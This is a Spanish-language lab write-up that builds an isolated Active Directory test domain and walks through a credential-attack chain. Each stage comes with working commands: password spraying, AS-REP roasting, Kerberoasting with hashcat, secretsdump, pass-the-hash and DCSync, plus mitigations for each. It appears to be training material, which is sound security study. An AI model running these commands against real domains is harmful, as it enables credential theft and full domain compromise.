# Documentación Técnica — AD Attack Lab

> Documentación completa del montaje del laboratorio y ejecución de la cadena de ataque.

---

## ÍNDICE

- [Documentación Técnica — AD Attack Lab](#documentación-técnica--ad-attack-lab)
  - [ÍNDICE](#índice)
  - [1. Configuración de red en Proxmox](#1-configuración-de-red-en-proxmox)
  - [2. Configuración DC01 — Windows Server 2022](#2-configuración-dc01--windows-server-2022)
    - [2.1 IP estática y DNS](#21-ip-estática-y-dns)
    - [2.2 Instalación de Active Directory Domain Services](#22-instalación-de-active-directory-domain-services)
    - [2.3 Promoción a Domain Controller](#23-promoción-a-domain-controller)
    - [2.4 Creación de usuarios vulnerables](#24-creación-de-usuarios-vulnerables)
  - [3. Configuración WS01 — Windows 10](#3-configuración-ws01--windows-10)
    - [3.1 IP estática](#31-ip-estática)
    - [3.2 Conectividad con el DC](#32-conectividad-con-el-dc)
    - [3.3 Unión al dominio](#33-unión-al-dominio)
    - [3.4 Habilitación de WinRM y desactivación del firewall](#34-habilitación-de-winrm-y-desactivación-del-firewall)
  - [4. Configuración Kali Linux](#4-configuración-kali-linux)
  - [5. Ataque 1 — Password Spraying](#5-ataque-1--password-spraying)
    - [Ejecución](#ejecución)
  - [6. Ataque 2 — AS-REP Roasting](#6-ataque-2--as-rep-roasting)
    - [Ejecución](#ejecución-1)
  - [7. Ataque 3 — Kerberoasting](#7-ataque-3--kerberoasting)
    - [Ejecución](#ejecución-2)
  - [8. Ataque 4 — SecretsDump](#8-ataque-4--secretsdump)
    - [Ejecución](#ejecución-3)
  - [9. Ataque 5 — Pass-the-Hash](#9-ataque-5--pass-the-hash)
    - [Ejecución](#ejecución-4)
  - [10. Ataque 6 — DCSync](#10-ataque-6--dcsync)
    - [Ejecución](#ejecución-5)
  - [Resumen de la cadena de ataque](#resumen-de-la-cadena-de-ataque)

---

## 1. Configuración de red en Proxmox

Se creó un Linux Bridge interno (`vmbr1`) en Proxmox sin tarjeta física asociada. Este bridge actúa como switch virtual aislado, sin salida a internet, conectando las tres VMs del laboratorio.

**Configuración del bridge:**
- Nombre: `vmbr1`
- CIDR: `192.168.100.1/24`
- Bridge ports: vacío (red interna sin tarjeta física)
- Autostart: activado

Kali Linux dispone de dos NICs: `eth0` conectada a `vmbr1` (red interna del lab) y `eth1` conectada a `vmbr0` (NAT con salida a internet para descargas).

---

## 2. Configuración DC01 — Windows Server 2022

### 2.1 IP estática y DNS

> <img src="img/W-Server/config1.png"> — Configuración IPv4 del DC01: IP `192.168.100.10`, máscara `255.255.255.0`, DNS `127.0.0.1` (apuntando a sí mismo como servidor DNS del dominio).

### 2.2 Instalación de Active Directory Domain Services

> <img src="img/W-Server/config2.png"> — Wizard de instalación del rol AD DS en Server Manager, añadiendo las herramientas de administración necesarias (Group Policy Management, AD DS and AD LDS Tools, PowerShell module).

### 2.3 Promoción a Domain Controller

> <img src="img/W-Server/config3.png"> — Configuración del bosque nuevo con dominio raíz `lab.local`. Se selecciona "Add a new forest" y se especifica el nombre del dominio.

### 2.4 Creación de usuarios vulnerables

Los usuarios se crean deliberadamente con configuraciones inseguras para practicar cada técnica de ataque:

**john.doe** — Usuario con contraseña débil (target de password spraying):
> <img src="img/W-Server/config4.png">— `New-ADUser -Name "john.doe" -AccountPassword (ConvertTo-SecureString "Password1" ...)`

**svc_sql** — Cuenta de servicio con SPN configurado (target de Kerberoasting):
><img src="img/W-Server/config5.png"> — `New-ADUser -Name "svc_sql" -AccountPassword (ConvertTo-SecureString "Service2026!" ...)` + `Set-ADUser svc_sql -ServicePrincipalNames @{Add="MSSQLSvc/dc01.lab.local:1433"}`

**backup.admin** — Usuario administrador de backup:
> <img src="img/W-Server/config7.png"> — `New-ADUser -Name "backup.admin" -AccountPassword (ConvertTo-SecureString "Backup2026" ...)`

**noauth.user** — Usuario sin pre-autenticación Kerberos (target de AS-REP Roasting):
> <img src="img/W-Server/config6.png"> — `New-ADUser -Name "noauth.user" ...` + `Set-ADAccountControl noauth.user -DoesNotRequirePreAuth $true`

---

## 3. Configuración WS01 — Windows 10

### 3.1 IP estática

>  <img src="img/W-Client/config1.png">— Configuración IPv4 de WS01: IP `192.168.100.20`, máscara `255.255.255.0`, DNS `192.168.100.10` (apuntando al DC para resolución de nombres del dominio).

### 3.2 Conectividad con el DC

> <img src="img/W-Client/config2.png"> — Verificación con `ipconfig` (IP `192.168.100.20`) y `ping 192.168.100.10` con 0% de pérdida de paquetes, confirmando conectividad con el DC.

### 3.3 Unión al dominio

> <img src="img/W-Client/config3.png"> — Propiedades del sistema mostrando el equipo `PC-01` configurado para unirse al dominio `lab.local`.

> <img src="img/W-Client/config4.png"> — Confirmación exitosa: "Se unió correctamente al dominio lab.local."

### 3.4 Habilitación de WinRM y desactivación del firewall

> <img src="img/W-Client/config5.png">— `Enable-PSRemoting -Force` ejecutado en PowerShell como Administrador. WinRM habilitado para permitir administración remota y movimiento lateral.

> <img src="img/W-Client/config6.png">— `Set-NetFirewallProfile -Profile Domain -Enabled False` para desactivar el firewall en la red de dominio y facilitar los ataques del lab.

---

## 4. Configuración Kali Linux

> <img src="img/Kali/config1.png">— Configuración de red de Kali: IP `192.168.100.30/24`, puerta de enlace `192.168.100.1`, DNS `192.168.100.1`. Interfaz `eth0` conectada a la red interna `vmbr1`.

**Instalación de herramientas:**

>  <img src="img/Kali/config2.png">— `sudo pip3 install impacket --break-system-packages` — Impacket ya instalado (v0.14.0.dev0).

> <img src="img/Kali/config3.png">— `sudo apt install -y bloodhound neo4j` — Instalación de BloodHound Community Edition y Neo4j (235 MB).

> <img src="img/Kali/config4.png"> — `sudo apt install -y crackmapexec` — Instalación de CrackMapExec.

> <img src="img/Kali/config5.png">— Descarga e instalación de Kerbrute v1.0.3 desde GitHub y configuración en `/usr/local/bin/kerbrute`.

---

## 5. Ataque 1 — Password Spraying

**¿Qué es?** Prueba una sola contraseña contra múltiples usuarios para encontrar credenciales válidas sin activar bloqueos de cuenta (a diferencia del bruteforce clásico).

**¿Por qué funciona?** Los usuarios con contraseñas débiles o predecibles son extremadamente comunes en entornos corporativos reales.

### Ejecución

> <img src="img/Kali/pen1.png">— Creación del fichero `users.txt` con los usuarios del dominio: `john.doe`, `svc_sql`, `noauth.user`, `backup.admin`, `administrator`.

> <img src="img/Kali/pen2.png"> — Ejecución de `kerbrute passwordspray --dc 192.168.100.10 --domain lab.local users.txt 'Password1'`. Resultado: 5 logins testeados en 0.135 segundos. Kerbrute no encontró coincidencias porque usa el puerto 88 directamente.

> <img src="img/Kali/pen3.png"> — Script `password_spray.py` propio usando Impacket para autenticación Kerberos. El script incluye manejo de errores diferenciando `KDC_ERR_PREAUTH_FAILED` (contraseña incorrecta), `KDC_ERR_CLIENT_REVOKED` (cuenta bloqueada) y otros errores.

**Mitigación:** Fine-grained password policies, monitorización de eventos 4625 (login fallido) y bloqueo tras N intentos con umbral bajo.

---

## 6. Ataque 2 — AS-REP Roasting

**¿Qué es?** Los usuarios con el flag `DoesNotRequirePreAuth` activo permiten obtener un ticket TGT cifrado con su contraseña sin necesidad de autenticarse primero.

**¿Por qué funciona?** El KDC responde con un AS-REP cifrado que puede crackearse offline. No requiere ninguna credencial válida previa.

### Ejecución

> <img src="img/Kali/pen4.png">— `impacket-GetNPUsers lab.local/ -dc-ip 192.168.100.10 -no-pass -usersfile users.txt`. El comando identifica que `noauth.user` tiene `UF_DONT_REQUIRE_PREAUTH` y devuelve el hash `$krb5asrep$23$noauth.user@LAB.LOCAL:245c142e...`.

> <img src="img/Kali/pen5.png"> — El hash se guarda en `hash_asrep.txt` y se lanza `hashcat -m 18200 hash_asrep.txt /usr/share/wordlists/rockyou.txt`. Hashcat crackea el hash en **15 segundos**.

**Resultado:** `noauth.user:Noauth123` 

**Mitigación:** Nunca deshabilitar la pre-autenticación Kerberos. Revisar regularmente con `Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true}`.

---

## 7. Ataque 3 — Kerberoasting

**¿Qué es?** Con credenciales válidas de cualquier usuario del dominio, se pueden solicitar tickets de servicio (TGS) para cuentas con SPN configurado. Estos tickets están cifrados con la contraseña de la cuenta de servicio y se crackean offline.

**¿Por qué funciona?** Las cuentas de servicio suelen tener contraseñas más débiles y menos rotación que las cuentas de usuario normales.

### Ejecución

> <img src="img/Kali/pen6.png"> — `impacket-GetUserSPNs lab.local/john.doe:Password1 -dc-ip 192.168.100.10 -request -outputfile tgs_hashes.txt`. Encuentra el SPN `MSSQLSvc/dc01.lab.local:1433` de `svc_sql` y obtiene el hash TGS `$krb5tgs$23$*svc_sql$LAB.LOCAL$...`.

> <img src="img/Kali/pen7.png"> — `hashcat -m 13100 tgs_hashes.txt /usr/share/wordlists/rockyou.txt`. Hashcat recorre 14.344.387 candidatos en 15 segundos.

**Resultado:** `svc_sql:Service2026!` 

**Mitigación:** Usar cuentas de servicio gestionadas (gMSA), contraseñas largas (>25 caracteres) y rotación automática. Monitorizar evento 4769 con tipo de cifrado RC4 (0x17).

---

## 8. Ataque 4 — SecretsDump

**¿Qué es?** Con acceso de administrador a una máquina, `secretsdump` extrae todos los hashes NTLM del SAM local y, si se ejecuta contra el DC, del NTDS.dit (base de datos de todos los usuarios del dominio).

### Ejecución

> <img src="img/Kali/pen8.png"> — `impacket-secretsdump lab.local/administrator:abc123@192.168.100.10`. El output muestra:
> - Hashes del SAM local del DC
> - LSA Secrets (claves de máquina, credenciales cacheadas)
> - **Todos los hashes NTLM del dominio** via DRSUAPI: `Administrator`, `krbtgt`, `john.doe`, `svc_sql`, `noauth.user`, `backup.admin`

**Resultado:** Hashes de todos los usuarios del dominio obtenidos 

**Hash del Administrator:** `3ec585243c919f4217175e1918e07780`

**Mitigación:** Habilitar Protected Users group, Credential Guard, y deshabilitar WDigest. Monitorizar evento 4662 (acceso a atributos de AD).

---

## 9. Ataque 5 — Pass-the-Hash

**¿Qué es?** Windows permite autenticarse usando el hash NTLM directamente, sin necesidad de conocer la contraseña en texto claro. Con el hash del administrador obtenido en el paso anterior, se puede autenticar contra cualquier servicio SMB del dominio.

### Ejecución

> <img src="img/Kali/pen9.png">— `crackmapexec smb 192.168.100.10 -u administrator -H '3ec585243c919f4217175e1918e07780'`

Output:
```
[+] lab.local\administrator:3ec585243c919f4217175e1918e07780 (Pwn3d!)
```

**Resultado:** Acceso completo al DC como Domain Administrator ✅ **(Pwn3d!)**

**Mitigación:** Implementar LAPS para contraseñas de administrador local únicas por máquina. Habilitar SMB signing. Usar cuentas de administrador separadas por nivel de privilegio (Tier model).

---

## 10. Ataque 6 — DCSync

**¿Qué es?** Simula el comportamiento de un Domain Controller solicitando replicación de credenciales. Con privilegios de Domain Admin, permite extraer el hash de cualquier usuario incluyendo `krbtgt`, que permite crear Golden Tickets.

### Ejecución

> <img src="img/Kali/pen10.png"> — `impacket-secretsdump -just-dc-user krbtgt lab.local/administrator@192.168.100.10 -hashes 'aad3b435b51404eeaad3b435b51404ee:3ec585243c919f4217175e1918e07780'`

Output:
```
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:17bd18eb053e83eea04668207eb4f106:::
krbtgt:aes256-cts-hmac-sha1-96:139a4c3bb0d320bd79bd8a0d6bb959c0614eea1cf2c596ed509643142bd4d6f1
krbtgt:aes128-cts-hmac-sha1-96:b704e35bd2faa40c502f4b727de84adf
krbtgt:des-cbc-md5:9b94a19d97ea1992
```

**Resultado:** Hash de `krbtgt` obtenido. Con este hash es posible crear **Golden Tickets** para persistencia indefinida en el dominio 

**Mitigación:** Rotar la contraseña de krbtgt dos veces tras un incidente. Monitorizar evento 4742 (cambio en cuenta de máquina) y eventos de replicación de AD desde fuentes inesperadas.

---

## Resumen de la cadena de ataque

```
[Sin credenciales]
       │
       ▼
Password Spraying ──→ john.doe:Password1
       │
       ▼
AS-REP Roasting ──→ noauth.user:Noauth123
       │
       ▼
Kerberoasting ──→ svc_sql:Service2026!
       │
       ▼
SecretsDump ──→ Todos los hashes NTLM del dominio
       │
       ▼
Pass-the-Hash ──→ administrator (Pwn3d!)
       │
       ▼
DCSync ──→ krbtgt hash → Golden Ticket posible
       │
       ▼
[Domain Admin comprometido] 
```

**Tiempo total de ejecución:** Menos de 2 horas desde red interna sin credenciales iniciales.
